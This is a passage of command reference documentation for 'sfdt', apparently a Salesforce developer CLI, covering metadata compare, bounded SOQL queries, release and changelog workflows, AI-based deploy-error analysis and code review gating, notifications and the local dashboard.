2. Diffs the two inventories, classifying each component as `source-only`, `target-only`, or `both`.
3. Writes the result to `logs/compare-latest.json`.

**What an org's inventory holds:** every metadata type the org lists (`sf org list metadata-types`) and its child types (`CustomField`, `ListView`, `WorkflowAlert` and the others the org names as `childXmlNames`). Reports, dashboards, documents and email templates are listed folder by folder, because the org lists none of them without a folder; a report in a nested folder is listed under the whole path, as in the source (`Sales/West/Pipeline`). The org's own folders are compared with the folders of the local source.

**What is not compared:** a type is compared only when both sides list it. A type that one of the orgs cannot list, that could not be listed, or of which a folder could not be listed is left out, and so is a child type that a local source keeps inside the file of its parent (a `WorkflowAlert`, a sharing rule and the like; custom labels are compared). Their members are in no status. `sfdt compare` prints these types with the reason, and `notCompared` in `logs/compare-latest.json` holds them all.

**Standard and managed components:** a member that only one side has carries `origin` in the results when its org marks it: `managed` for a member of a namespace or of an installed package, `standard` for a standard object and a standard app. `sfdt compare` prints how many there are. The org gives no such mark for standard list views, layouts and profiles, so those are listed as any other member that only the org has.
4. If `--output` is provided, generates a `package.xml` of source-only components — ready to use as a deployment manifest for promoting source to target.

**Names only, unless you ask for content:** without `--content`, `both` says only that both sides have a member of that name. The command prints `Names only: the content of the N component(s) in both was not compared`, and `contentCompared` in `logs/compare-latest.json` is `false`.

**`--content`:** the components both sides hold are retrieved from each org, in source format, into a temporary project that is deleted again; the local side is read where it is. Nothing is written into the project. A component is then `both` when the two sides hold the same files with the same content (spaces and line breaks at the end of a text file aside), `different` when they do not, and `not-compared`, with a `reason`, when it could not be compared: a profile, permission set, muting permission set or permission set group (a retrieve returns only the part of such a file that belongs to the other components of the same request), a component kept inside the file of its parent (a custom label is part of `CustomLabels`, which is compared), a folder, and a component a retrieve did not return (`retrieveErrors` holds what the retrieves reported). An org writes values into a file that a file written by hand can leave out (`<externalId>false</externalId>` in a field, for example), so a local component that was never retrieved from an org can show as `different` from the org it was deployed to. The retrieves take as long as a pull of the same components.

**Output:** Results are visible in the web dashboard's Compare page, where you can filter by status and trigger an XML diff of individual components that exist in both sides. The page compares names; tick **Compare content** before **Run comparison** to compare the content as `--content` does. Without it the page says that content was not compared and shows such a component as **In both**, not as a match or a difference.

**See also:** [Drift vs Compare](#drift-vs-compare-choosing-the-right-tool)

---

### sfdt soql

The SOQL/SOSL toolkit — the query and schema lifecycle in one command family: find sObjects, describe their fields and relationships, validate a query without running it, check the org's query plans, and finally execute it with a row bound enforced (never an unbounded dump). All subcommands are read-only against the org and support `--json`.

```bash
sfdt soql search invoice --category custom          # which objects match "invoice"?
sfdt soql describe Account --filter phone           # field inventory (filtered)
sfdt soql relationships Contact                     # parent lookups + child subqueries
sfdt soql validate "SELECT Id FROM Account"         # local checks + org LIMIT 0 round-trip
sfdt soql plan "SELECT Id FROM Case WHERE Status='Open'"   # REST explain: cost/selectivity
sfdt soql query "SELECT Id, Name FROM Account" --limit 50  # bounded execution
sfdt soql query "SELECT Id FROM Contact" --out contacts.csv # export raw rows (csv/json)
sfdt soql sosl "FIND {Acme} IN ALL FIELDS RETURNING Account(Id, Name)"
```

**Subcommands:**

| Subcommand | Description |
|---|---|
| `search [term]` | Find sObjects by case-insensitive name substring (`--category all\|custom\|standard`, `--limit <n>`); matches show approximate record counts (`recordCounts`, `largeObjects` in `--json`; `recordCountWarning` with the reason when the counts could not be read) |
| `describe <sobject>` | Fields (type, picklists, references), key prefix, child relationships, and the approximate record count with a hint for objects over 200,000 records (`recordCount`, `sizeHint` in `--json`; `recordCountWarning` when the count could not be read; when the org's counts leave the object out, which sf does for objects with no counted records, `recordCount` stays `null` rather than `0` and `recordCountNote` says so) (`--filter <term>`, `--tooling`) |
| `relationships <sobject>` | Parent lookups (dot notation) and child relationships (subqueries) (`--direction parent\|child\|both`) |
| `validate <query>` | Local static checks plus an org `LIMIT 0` round-trip; exits non-zero when invalid (`--local-only`, `--tooling`) |
| `plan <query>` | Org query plans via the REST explain endpoint — the query is never executed (`--api-version <ver>`; default: the project's `sourceApiVersion`, else the registry default described under [sfdt manifest](#sfdt-manifest)) |
| `query <soql>` | Bounded SOQL execution (`--limit <n>`, `--tooling`, `--all-rows`, `--out <file>`, `--format json\|csv`) |
| `sosl <search>` | Bounded SOSL execution (`--limit <n>`, `--out <file>`, `--format json\|csv`) |

**Bounded execution:** `query`/`sosl` never run unbounded. The effective row cap is `--limit`, defaulting to `soql.defaultLimit` (200) and clamped to `soql.maxLimit` (2000) — both configurable in `.sfdt/config.json`. A `LIMIT` already in the query is kept only when it is at or under the cap; results carry `bound` and `truncated` metadata so CI consumers can tell a complete result from a capped one.

**Validation degrades gracefully:** with no reachable org, `validate` reports its local-only verdict with a warning — it never fabricates an org pass. `--out` exports write the **raw** records to disk (the `{status, result, warnings}` envelope exists on stdout only).

All read-only pieces are exposed to MCP as `sfdt_soql_search`, `sfdt_soql_describe`, `sfdt_soql_validate`, `sfdt_soql_plan`, and `sfdt_soql_query` (see [MCP.md](MCP.md)), and the family appears in the VS Code command tree as "SOQL Toolkit".

---

## Commands: Release Management

### sfdt release

Generates a versioned release manifest, optionally creates AI-powered release notes, and walks you through a git commit → tag → deploy → push workflow.

```bash
sfdt release 1.5.0
sfdt release                          # suggests the next version and asks
sfdt release 1.5.0 --yes              # no questions: commit and tag, no push, no deploy
sfdt release 1.5.0 --yes --no-tag     # no questions: commit only
sfdt release 1.5.0 --no-commit --json # only write the files; result as a JSON envelope
```

**Arguments:**

| Argument | Description |
|---|---|
| `[version]` | Release label, usually a semver version (e.g. `1.5.0`). If omitted, sfdt suggests the next patch version (from the newest `rl-X.Y.Z-package.xml` in the manifest directory, else from the newest `v*` tag): it asks at a terminal and takes the suggestion when nothing can be asked (`--yes`, `--json`, no terminal). With no earlier release to count from, a run that cannot ask stops and asks for a version. |

**Options:**

| Option | Description |
|---|---|
| `--package <name\|all>` | Package directory to release (default `all`). A named package reads only that directory, uses `changelogs/<name>.md`, and adds `-<name>` to the manifest file names (or writes into `manifest/release/<name>/` with `manifestLayout: subpath`). |
| `--name <label>` | Release label; wins over the argument. `today` resolves to the date. |
| `--yes` | Commit and tag without asking. Never pushes and never deploys. |
| `--no-commit` | Write the files only: no commit, and so no tag |
| `--no-tag` | Do not create the git tag |
| `--json` | Emit `{version, package, files, notDeleted, committed, commit, tag, pushed, deployed}` as a JSON envelope on stdout. `notDeleted` lists the removed components that are not in `destructiveChanges.xml`, each with its reason (see [sfdt manifest](#sfdt-manifest)). It asks nothing, so it needs `--yes` or `--no-commit`. |

**What happens:**

1. Generates the release files in `manifest/release/`: `rl-1.5.0-package.xml`, `rl-1.5.0-destructiveChanges.xml` when components were removed, and `rl-1.5.0-README.md` with the component list and the deploy commands. In order:
   - **Guards.** The release stops if the tag `v1.5.0` exists, if `rl-1.5.0-package.xml` is already pending or under `deployed/`, or if the directory is not a git repository. With uncommitted changes to tracked files it asks "Continue anyway?".
   - **Baseline.** Normally the newest `v*` tag. On a `feature/`, `bugfix/` or `hotfix/` branch it asks: the branch's divergence from `main`, the previous tag, or a commit you name. With no tag yet it asks: divergence from `main`, the `main` branch, a commit, or the whole source (a first release).
   - **Components.** The same engine as [sfdt manifest](#sfdt-manifest): types from the Salesforce metadata registry, renames and removed components in `destructiveChanges.xml`, individual custom labels. A removed component that is not deleted because the source may still hold it is named with its reason in the progress lines, under "Removed Components Not Deleted" in the README and in `notDeleted` of the `--json` result. A changed file with no metadata type fails the release before anything is written; add it to `.forceignore` if it is not metadata. A changed file of a type no manifest can list (the Data Cloud files of a `d360` folder) fails it too.
   - **Changelog.** If the changelog has entries under `## [Unreleased]` and no `## [1.5.0]` section yet, it asks whether to move them under `## [1.5.0] - <date>` (you can preview first). If Unreleased is empty it offers to ask the AI provider for the update. The AI's answer is printed. sfdt does not write it to the file: when the changelog is the same afterwards, it says that the file was not changed, and you add the entries yourself.
2. If AI is enabled, prompts: "Generate AI-powered release notes from git log?" If yes, the AI reads recent commits and writes structured release notes to `release-notes/rl-1.5.0-RELEASE-NOTES.md`.
3. Stages the manifest files, `CHANGELOG.md`, and release notes.
4. Prompts to commit the staged files with message `release: Generate manifests for 1.5.0`.
5. Prompts to create an annotated git tag (`v1.5.0`).
6. Prompts: "Proceed to deployment?" If yes, runs the deployment script.
7. Prompts to push the tag to origin.

Every step in the git workflow is optional — you can bail out at any confirm prompt. A commit or tag that git refuses ends the command with an error.

**Without a terminal** (CI, a pipe, `SFDT_NON_INTERACTIVE=true`) and with `--json`, nothing can be asked. Without `--yes` or `--no-commit` the command stops with a message that names the flags, and writes nothing. With `--yes` or `--no-commit` it asks nothing, at a terminal too:

- It never pushes and never deploys. Those happen only at a prompt.
- `--yes` stops when tracked files have uncommitted changes, so the release commit cannot pick up other work.
- It stops when nothing changed since the last release tag, and, as at a terminal, when a changed file maps to no metadata type or to a type no manifest can list (the manifest would leave it out).
- With no release tag yet it includes every file of the source path. On a `feature/`, `bugfix/` or `hotfix/` branch it compares with where the branch left `main`.
- The entries under `## [Unreleased]` move to the new version, unless the changelog already has a section for it. AI release notes are skipped.

---

### sfdt changelog

Manages changelog files. Three subcommands: `generate`, `release`, and `check`. All subcommands support an optional `--package <name>` flag to scope operations to a specific package directory's changelog (stored in `changelogs/<name>.md` by default). Without `--package`, all commands operate on the global `CHANGELOG.md`.

#### sfdt changelog generate

Uses AI to analyze recent git commits and generate `[Unreleased]` entries. Creates the file from a standard template if it does not exist.

```bash
sfdt changelog generate
sfdt changelog generate --limit 30
sfdt changelog generate --package marketing
```

**Options:**

| Option | Description |
|---|---|
| `--limit <n>` | Number of commits to analyze (default: 20) |
| `--package <name>` | Scope to a specific package directory; writes to `changelogs/<name>.md` |

The AI categorizes changes into Added, Changed, Fixed, Deprecated, Removed, and Security sections. After the AI produces the entries, sfdt asks whether to append them to the `[Unreleased]` section.

Requires `features.ai: true` and a configured provider.

---

#### sfdt changelog release

Moves the `[Unreleased]` section to a new versioned section with the current date.

```bash
sfdt changelog release 1.5.0
sfdt changelog release 1.5.0 --package marketing
```

**Arguments:**

| Argument | Description |
|---|---|
| `<version>` | Semver version string. Must match `X.Y.Z` format. |

**Options:**

| Option | Description |
|---|---|
| `--package <name>` | Target a specific package changelog (`changelogs/<name>.md`) |

This command edits the changelog file in place. Run it just before tagging a release. It does not commit — stage and commit the file yourself (or run `sfdt release` which does this as part of its git workflow).

---

#### sfdt changelog check

Validates that the changelog is in sync with the current git state. Warns if you have uncommitted code changes but the `[Unreleased]` section is empty.

```bash
sfdt changelog check
sfdt changelog check --package marketing
```

**Options:**

| Option | Description |
|---|---|
| `--package <name>` | Check a specific package changelog; scopes the git status check to that package's path |

Use this as a pre-commit or CI check to enforce that changes are documented before merging. Exits with code `1` if the changelog needs updating.

---

## Commands: AI Intelligence

### sfdt explain

Analyzes a Salesforce deployment error log. Always runs a fast heuristic scan first (offline-capable), then optionally passes the log to AI for a deeper analysis with root cause identification, failing component list, and suggested fixes.

The best input is the structured result: `sf project deploy start|validate|report|resume|quick --json`. `sfdt explain` reads it first, from `result.details.componentFailures` and `result.details.runTestResult` (failures, coverage warnings) plus the deploy notifications, so every failure is reported whatever its wording, with its component, file and line. An sf error envelope is reported by its name and message, and an sfdt deploy archive (`logs/deploy-results/*.json`) holding such a result is read the same way. With a structured result the AI gets these failures rather than the whole JSON. When they are more than the AI provider takes as one command-line argument (128 KB, 30 KB on Windows), the first ones of each kind go to it, very long messages are cut, and the command says how many it left out (a project context larger than a quarter of that size is left out first when that lets more of the failures through, which is also said); the summary it prints itself is not affected. The pattern list below is used for pasted terminal text, and on the problem text of each structured failure.

```bash
sfdt explain                          # analyze the newest deploy log or deploy-history entry in logs/
sfdt explain logs/deploy-2026-04.log  # analyze a specific file
sfdt explain --from-stdin             # pipe a log from another command
sf project deploy report --job-id <id> --json | sfdt explain --from-stdin   # structured result (best)
sf project deploy start ... 2>&1 | sfdt explain --from-stdin
sfdt explain --latest                 # explicit: same as the default
```

**Options:**

| Option | Description |
|---|---|
| `[file]` | Path to a log file to analyze |
| `--from-stdin` | Read log content from stdin (pipe-friendly) |
| `--latest` | Explicitly use the newest deploy log or deploy-history entry in the configured log directory (the default) |

With no file and no `--from-stdin`, `sfdt explain` reads the newest of: a deploy log at the top of the log directory (`deploy*.log`, `deploy*.txt` or `deploy*.json`, such as `deploy-latest.log` from the dashboard or `sf project deploy report --json > logs/deploy.json`) and a deploy-history entry (`logs/deploy-results/*.json`, written by `sfdt deploy` without `--smart` when it deployed or tried to; it holds what `sf` printed). A validation and `sfdt deploy --smart` write no entry: pipe their result to `--from-stdin`. Logs of other kinds, such as test or quality output, are never picked, however new. When there is none it says so and suggests `sf project deploy report --use-most-recent --json | sfdt explain --from-stdin`.

When the AI run fails, gives no answer or is cut off, the command prints the reason and exits 1. With AI off or not available it prints the pattern-based analysis only and exits 0.

**Heuristic patterns (offline, no AI required):**

- Missing fields on objects (`No such column '...' on entity '...'`)
- Unknown Apex symbols (`Variable does not exist`)
- Undefined types (`Invalid type`)
- Coverage failures (`Average test coverage ... is X%`)
- Insufficient access rights, duplicate value constraints, inaccessible entities
- Dependency order (`no CustomField named ... found`, `Entity of type ... cannot be found`, `INVALID_CROSS_REFERENCE_KEY`): deploy the referenced component first or in the same deployment
- `CANNOT_INSERT_UPDATE_ACTIVATE_ENTITY`, naming the trigger, flow or validation rule that failed
- Apex test failures in a deploy (`Test Failures [n]`) and failed assertions
- API version retirement (`API versions up to N are deprecated`, `The API version must be greater than N`, `UNSUPPORTED_API_VERSION`)

**AI analysis (when enabled):** Produces a structured report with:
- **Root Cause** — one or two sentences on the most likely failure cause
- **Failing Components** — bulleted list of component names and their specific errors
- **Suggested Fixes** — ordered, actionable steps with file paths and commands. The prompt lists the current `sf` commands (checked against Salesforce CLI 2.161.16) and the model may name only those, so it does not suggest retired command names
- **References** — relevant metadata types or Salesforce documentation

For a plain-text log over 512 KB, only the last 512 KB is scanned for the patterns above and sent to the AI, since deployment errors appear at the bottom. A structured result is read whole, up to 64 MB.

---

### sfdt review

AI-powered code review of your current branch changes versus a base branch. Analyzes the git diff and reports issues across five categories.

```bash
sfdt review
sfdt review --base develop
sfdt review --max-diff-kb 512
sfdt review --base origin/main --fail-on high --comment   # CI: post the review, fail on HIGH or CRITICAL
sfdt review --json > review.json
```

**Options:**

| Option | Description |
|---|---|
| `--base <branch>` | Base branch to diff against (default: `main`). An empty value (an unset CI variable) is refused |
| `--agent` | Non-interactive agent mode: do not block waiting on the AI session; the review is printed when it is done |
| `--max-diff-kb <n>` | Cap on the diff sent to the AI, in KB: a whole number above 0 (default `96`; `0`, negatives, fractions and words are refused). Whole files that do not fit are left out and named to the model; a single file larger than the cap is cut. With the `claude`, `gemini` and `openai` providers, which get the whole prompt as one command-line argument (at most 128 KB on Linux), the cap is lowered as needed so the prompt fits as it is sent (after secrets are redacted, which can make it longer), and the review says so |
| `--no-code-analyzer` | Do not run Salesforce Code Analyzer v5 on the changed files first |
| `--json` | Print one JSON envelope on stdout: `reviewed`, `excluded`, `omitted`, `truncated`, `empty` (no diff text from git, as for a class it calls binary), `binaryAssets` (images and other binary assets, not reviewed), `links` (symbolic links and submodules, not reviewed) and `redacted` (text that may be code was removed as a secret) files, the Code Analyzer result, `findings` (severity, category, file, line, what, why, fix), `counts` per severity, `findingsReliable` (`false` when the review has no clear verdict; `warnings` says why), the `gate` result, the `comment` result and the review text |
| `--fail-on <severity>` | Exit `1` when a finding is at or above `critical`, `high`, `medium` or `low`. A review without a clear verdict also fails, with a warning that says why, and so does a change the review did not see in full: a file cut or left out by the size cap, a file git gives no text for (unless it is a binary asset such as an image), a symbolic link or submodule, a package directory outside the project folder, or text that may be code and was redacted (see "How the gate reads a review") |
| `--comment` | Post the review as a comment on the pull request, through the same sink as `sfdt pr comment` (needs the GitHub CLI, `gh`); exit `1` if it cannot be posted |
| `--pr <number>` | Pull request number for `--comment` (default: the PR of the current branch) |

Only files under the project's package directories (`packageDirectories` in `sfdx-project.json`) are sent; lockfiles, CI files and other files outside them, and static resources (files under a `staticresources` folder that is not inside another metadata folder such as `classes` or `uiBundles`, and holds no bundle folder such as `lwc`), are not. Any file name works, including names with spaces or non-ASCII characters. The prompt names what was left out: the first 20 files of each kind, and how many more there are. When the project is a subdirectory of the git repository, only changes inside the project are looked at.

If git cannot compute the diff (for example a `--base` that does not exist, as on a shallow CI clone without the base branch fetched), the review stops with git's error and exits `1`; it never reports "No changes found" for a failed git call. It also stops with exit `1` when git lists changed files but gives no diff text for any of them (binary assets such as images aside), when the AI provider fails, and when the provider reports that its answer was cut off, even if it returned some text. The `http` provider reports a cut-off as `finish_reason` (`length`, `content_filter` and similar), and the `claude` and `codex` CLIs are expected to end with a non-zero exit code. The `gemini` CLI prints the partial text and reports nothing, so a cut-off there is noticed only with `--json`, `--fail-on` or `--comment`, where the verdict at the end is missing. When every changed file is outside the package directories, a static resource or a binary asset, it says there is nothing to review, and exits `0` without calling the AI provider.

**How the gate reads a review.** With `--json`, `--fail-on` or `--comment`, the prompt also asks the model for one machine-readable verdict: a fenced JSON block that lists its findings (`{"sfdtFindings": [{"severity": "high", ...}]}`) and is the very last thing in the answer. The verdict is what counts. `sfdt` takes it out before it prints, posts or returns the review. The review has a clear verdict only when the block is at the end, is there once, is valid JSON that holds only that list and no `\u` escape, and has only the severities `critical`, `high`, `medium` and `low`, and when the text does not contradict it in one of these places:

- The finding headings (`**[SEVERITY] Category — File:Line**`) list the same number of findings of each severity, and no heading under Findings or the Summary has a file location with an unknown severity (`[BLOCKER] Security — a.cls:12`).
- No tag or label (`[CRITICAL]`, `Critical: ...`, a `Severity:` field, a table cell) names a severity above the worst one in the verdict.
- The counts in the Summary sentence ("2 issues found (0 critical, 1 high, ...)") are those of the verdict.
- With an empty verdict, the Summary says "No issues found in this diff." and there is no text under Findings or any other heading except Summary and Notes ("None." is fine).
- Every code block in the text is closed.

Anything else is "no clear verdict": the review is still printed, a warning says why, and `--fail-on` fails; run the review again. The rest of the text is not judged. Severity words in ordinary sentences ("safe for high-volume loads", "the enum value HIGH") do not fail a review, and neither does a problem that the model describes only in a sentence and leaves out of its verdict, so read the review as well. Text in code blocks and quotes is not compared with the verdict, except that with an empty verdict it counts as text under its heading. Dismissed Code Analyzer findings belong under Notes, named by rule and location without a severity label; the prompt asks for that.

The gate judges what the model reported about the diff it was sent. It never passes when git gives no text for a changed file under a package directory, because the review did not see that file; binary assets are the one exception (below). Git calls a file binary when it holds a NUL byte, is saved as UTF-16, or has a `.gitattributes` rule such as `*.cls binary`. The file is named in the warning, in `empty` and in the PR comment: save it as UTF-8 or remove the rule, or review it by hand.

A changed binary asset does not fail the gate, because there is no text in it to review. That is a file git calls binary whose name marks it as an image, font, archive, audio, video, PDF or Office file, or that is a `contentassets/*.asset` or `siteDotComSites/*.site` file. It is named as not reviewed in the prompt, the warning, `binaryAssets`, `gate.notReviewed` and the PR comment. Every other file git calls binary fails the gate, whatever its type. When only binary assets changed, there is nothing to review and the exit code is `0`.

The gate also fails when the review did not see all of the change for one of these reasons. `gate.reason` says which, `gate.notReviewed` lists the files, and the PR comment names them.

- **The size cap** cut a file or left it out. Raise `--max-diff-kb`, or review against a nearer `--base`. When the cap was lowered because the provider takes the prompt as one command-line argument, use the `http` provider.
- **A symbolic link or a submodule** changed: the diff shows only where it points.
- **A package directory outside the project folder**, such as `../shared` in `sfdx-project.json`: its changes are not in the diff, so the gate always fails for such a project.
- **Redaction removed text that may be code.** Secrets are redacted before the diff is sent. When the removed text spans lines, or is an expression such as a call with arguments (`token = sign(user, key)`) or a second assignment, the model did not see that code. A plain value, a name (`auth.token`) or a call without arguments does not fail the gate, and neither does a line the change did not touch.

A file moved into the package directories is sent in full, as a new file.

**Code Analyzer findings as grounding.** Before the AI pass, `sfdt review` runs `sf code-analyzer run` (Recommended rules) on the changed files that still exist, with the package directories as the workspace, and gives the model the findings on those files (violations in files the change did not touch are dropped, and counted). The model is told to confirm or dismiss each one and explain it, and to spend its own review on what rules cannot see, rather than hunting for rule-detectable issues itself. Code Analyzer v5 is a just-in-time plugin of the Salesforce CLI; `sfdt review` runs it only when it is already installed (`sf plugins install code-analyzer`), so a review never installs a plugin. When it is not installed, or its run fails, the review says so and goes on without rule-based findings. The same happens when the project's `code-analyzer.yml` holds a setting not known to be safe (see [Code Analyzer configuration](#code-analyzer-configuration)). When violations were dropped, an engine failed, or the run's exit code or total does not fit its results, the prompt, the console, the PR comment and the `--json` warnings say so. If violations were reported but none matches a reviewed file, the result is "none could be matched" (`codeAnalyzer.status` `unmatched`), not "no violations"; if there are no violations on the reviewed files but the run may be incomplete, the status is `incomplete`.

Requires `features.ai: true` and a configured provider.

**What it checks:**

- **Governor Limits & Performance** — SOQL/DML inside loops, unbulkified operations, missing LIMIT clauses, inefficient collections
- **Security** — SOQL and DML that skip the running user's access checks (the fix it suggests is `WITH USER_MODE` in SOQL and `AccessLevel.USER_MODE` on `Database` methods, never `WITH SECURITY_ENFORCED`, which does not compile at API 67.0 and later), `without sharing` or `SYSTEM_MODE` with no stated reason, SOQL injection via string concatenation, sensitive data in debug logs. The guidance follows the `apiVersion` in the `-meta.xml` of each reviewed class or trigger, as committed on the branch (the project's `sourceApiVersion` when it has no such file; a file in which sfdt does not find exactly one plain version, for example one with comments or conflict markers, counts as unknown): below 67.0 Apex runs in system mode by default, from 67.0 in user mode. When the versions differ, the prompt names the files of each group, at most 50 per group, and has the model assume system mode for a file it does not name
- **Null Safety & Error Handling** — Missing null checks, unhandled exceptions in `@AuraEnabled` methods, missing try/catch around DML
- **Test Coverage** — Changed Apex classes without corresponding test class updates, missing assertions, no bulk test scenarios
- **LWC Best Practices** — Wire vs imperative Apex misuse, missing error handling, inline boolean expressions in templates, missing `disconnectedCallback` cleanup

Each finding is rated CRITICAL, HIGH, MEDIUM, or LOW with a specific line reference from the diff. The AI can also read the full source files for additional context.

With `--json`, `--fail-on` or `--comment` the AI provider runs without blocking (as with `--agent`) and sfdt reads its answer: the severities come from the verdict at its end, and the category, location, what, why and fix of each finding from the `**[SEVERITY] Category — File:Line**` headings the review prompt asks for (also written as a `###` heading, a list item or a numbered item), or from the verdict when the text has no such headings. The `http` provider does not stream, so without these options its review is printed when it is complete. Without `--fail-on` the exit code does not depend on the findings.

#### Code Analyzer configuration

Code Analyzer loads `code-analyzer.yml` (or `.yaml`) from the project folder. Some of its settings run code: `eslint_config_file` and `auto_discover_eslint_config` load a JavaScript file, `python_command` and `java_command` start a program, and `java_classpath_entries` loads Java classes. A PMD ruleset (`custom_rulesets`) can read environment variables and local files and send them to a server. A branch you review can set them, so `sfdt review`, `sfdt quality`, `sfdt quality --gate` and the dashboard do not start Code Analyzer when the file has any setting that is not known to be safe. They name the setting; `sfdt quality --gate` then fails, because the scan did not run.

Rule overrides, `ignores`, `suppressions`, custom regex rules and the file `sf code-analyzer config` generates work as before. `sfdt quality --gate` fails when a branch changes them, until you pass `--allow-analyzer-config`. sfdt gives Code Analyzer these settings with `--config-file` and adds an ESLint config of its own, so that ESLint loads code from the installation of Code Analyzer only, not from the project's `node_modules`. In a project that sets `eslint_ignore_file`, ESLint comments in the source (`eslint-disable` and others) then have no effect, because such a comment can turn on a rule that runs the project's `.eslintrc.js`. If you trust the repository, set `SFDT_ALLOW_UNSAFE_CONFIG=1` to run Code Analyzer with every setting.

---

### sfdt pr-description

Generates a GitHub PR description or Slack announcement from the changes between two refs. The AI reads the commit log and the metadata component breakdown to produce a professional, concise description. The breakdown comes from the same registry-backed engine as `sfdt manifest`; changed files with no metadata type are listed in the prompt rather than dropped (this command does not fail on them).

```bash
sfdt pr-description                            # GitHub format, main...HEAD, print to stdout
sfdt pr-description --format slack            # Slack mrkdwn format
sfdt pr-description --format markdown         # plain markdown
sfdt pr-description --base develop            # diff from develop
sfdt pr-description --output pr-body.md       # write to file
sfdt pr-description --commit-limit 50         # include up to 50 commits in the context
```

Can also be called as `sfdt pr-desc`.

**Options:**

| Option | Description |
|---|---|
| `--base <ref>` | Base branch or ref (default: `main`) |
| `--head <ref>` | Head ref (default: `HEAD`) |
| `--format <fmt>` | `github` (GitHub-flavored markdown), `slack` (Slack mrkdwn), or `markdown` (plain markdown). Default: `github` |
| `--output <path>` | Write the result to a file instead of stdout |
| `--commit-limit <n>` | Maximum number of commits to include in the AI context (default: 30) |

**GitHub format** produces: Summary, Metadata Changes (grouped by type), Test Plan checklist, Rollback instructions.

**Slack format** produces: a Slack mrkdwn-formatted announcement with bold/emoji formatting, a 1–2 sentence summary, and 3–5 bullet points of key changes.

Requires `features.ai: true` and a configured provider.

---

### sfdt ai

Run a prompt directly through the configured AI provider and print the result to stdout. Useful for ad-hoc AI queries from scripts or the terminal without opening a chat interface. When the provider fails, gives no answer or is cut off, the reason is on stderr and the exit code is 1.

```bash
sfdt ai prompt "Summarize the latest deployment log"
sfdt ai prompt "What does the error 'FIELD_CUSTOM_VALIDATION_EXCEPTION' mean in Salesforce?"
```

Requires `features.ai: true` and a configured provider.

---

## Commands: Operations

### sfdt config

Read and write individual `.sfdt/config.json` values from the command line using dot notation.

```bash
sfdt config get defaultOrg
sfdt config get deployment.coverageThreshold
sfdt config set deployment.coverageThreshold 80
sfdt config set features.ai true
```

Values are coerced automatically: `"true"` / `"false"` become booleans, numeric strings become numbers, everything else stays a string.

---

### sfdt notify

Provider-agnostic, multi-channel notifier. Dispatches a deployment lifecycle event — or the latest org-health snapshot — to one or more channels: **Slack**, **MS Teams**, **Google Chat**, **generic webhook**, **Grafana Loki**, and **email** (via a lazy-loaded `nodemailer`).

```bash
sfdt notify deploy-success
sfdt notify deploy-failure --org production --version 1.5.0
sfdt notify test-failure --message "Coverage dropped below threshold"
sfdt notify snapshot --type audit          # push the latest audit snapshot
sfdt notify snapshot --type monitor        # push the latest monitor snapshot
```

**Arguments:**

| Argument | Description |
|---|---|
| `<event>` | A lifecycle event (e.g. `deploy-success`, `deploy-failure`, `test-failure`, `release-created`, `harness-escalation`), or `snapshot` to push the latest org-health snapshot |

**Options:**

| Option | Description |
|---|---|
| `--type <kind>` | For `snapshot`: which snapshot to send — `audit` or `monitor` |
| `--version <ver>` | Version label to include in the notification |
| `--org <alias>` | Org alias to display (defaults to `config.defaultOrg`) |
| `--message <msg>` | Custom message body |
| `--json` | Print only a JSON envelope on stdout (no human text), for `snapshot` and for every lifecycle event. Success: `{ status: 0, result: { type, org, severity, attempted, sent, failed }, warnings }`; `type` is `audit`/`monitor` for a snapshot and the event name otherwise, and `severity` is `null` for a lifecycle event. `attempted` and `sent` list channel names; `failed` lists `{ channel, error }`. If any channel fails, notifications are not configured, there is no snapshot or the event is unknown, the output is an error envelope (`status` 1) and the exit code is 1; for a failed send its `data` holds the same summary. Each `error` is a short classified reason (for example `http 404`, `dns lookup failed`, `recipient rejected`): it never copies a response body or SMTP reply, and the channel's own webhook URL, header values, SMTP host, user and password, and sender and recipient addresses are masked from it (whole values of four characters or more, parts such as path segments of six or more). Channel names are printed as configured. |

**Setup:** Channels are configured under the `notifications` block (`enabled` + a `channels[]` array). Each channel has an `events` filter and a `severityThreshold` that decides whether a given snapshot/event is loud enough to send. Channel secrets are referenced **by env-var NAME** (`webhookUrlEnv`, `headersEnv`, the SMTP `*Env` keys) — never inline.

For a webhook that requires authentication, use `headersEnv` — it maps a header name to the **name** of the env var holding its value, so the token stays out of `.sfdt/config.json`:

```json
{
  "type": "webhook",
  "name": "n8n",
  "webhookUrlEnv": "HARNESS_WEBHOOK_URL",
  "headersEnv": { "X-Auth-Token": "HARNESS_WEBHOOK_TOKEN" }
}
```

`headersEnv` wins over a literal `headers` entry of the same name. If a named env var is unset, that channel fails with an error naming the variable rather than sending the request unauthenticated.

A webhook URL must be a full `http://` or `https://` URL; any other value fails that channel before a request is made, with `webhook URL is not a valid http(s) URL`. When a channel fails, the human output shows the underlying error with that channel's own URL, header values, SMTP host, user and password, and addresses replaced by `[redacted]` (with the same length limits); text a remote service sent back (a response body, an SMTP reply) is otherwise shown as received.

```json
{
  "features": { "notifications": true },
  "notifications": {
    "enabled": true,
    "channels": [
      {
        "type": "slack",
        "webhookUrlEnv": "SLACK_WEBHOOK_URL",
        "events": ["deploy-failure", "test-failure"],
        "severityThreshold": "warn"
      }
    ],
    "summary": { "enabled": true }
  }
}
```

When `notifications.summary.enabled` is set, `notify` first builds an AI executive-summary digest (the editable `monitor-summary` prompt; the snapshot is redacted before it is sent; works for **every** provider) and uses it as the message body.

The org-health commands can push directly: `sfdt audit all --notify` and `sfdt monitor all --notify` dispatch the snapshot they just produced.

The legacy single-Slack shape (`notifications.slack.webhookUrl`) is still honoured for back-compat. If `features.notifications` is `false` or no channel is configured, the command exits with an error and prints setup instructions.

---

### sfdt ui

Starts a local Express server and opens the SFDT web dashboard in your browser. The dashboard reads log files from `logs/` and provides live-run capability for preflight, drift, and smoke scripts.

```bash
sfdt ui                   # opens http://localhost:7654
sfdt ui --port 8080       # custom port
sfdt ui --no-open         # start without opening the browser
```

**Options:**

| Option | Description |
|---|---|
| `-p, --port <n>` | Port to listen on (default: 7654) |
| `--no-open` | Start the server without opening the browser automatically |

The server binds to `127.0.0.1` (localhost only — not exposed to the network).

**Build requirement:** The dashboard must be compiled before first use:

```bash
npm run build:gui
```

When `gui/dist/` is missing, the server shows a build-instructions page instead of the dashboard. The pre-built `gui/dist/` is included in the published npm package so end users don't need to build it.

### sfdt update

Check npm for a newer `@sfdt/cli` and update to it.

```bash
sfdt update           # asks before installing
sfdt update --force   # no prompt
```

How it updates depends on how sfdt was installed:

| Install | What `sfdt update` does |
|---|---|
| `npm install --global @sfdt/cli` | Runs `npm install --global @sfdt/cli@latest` |
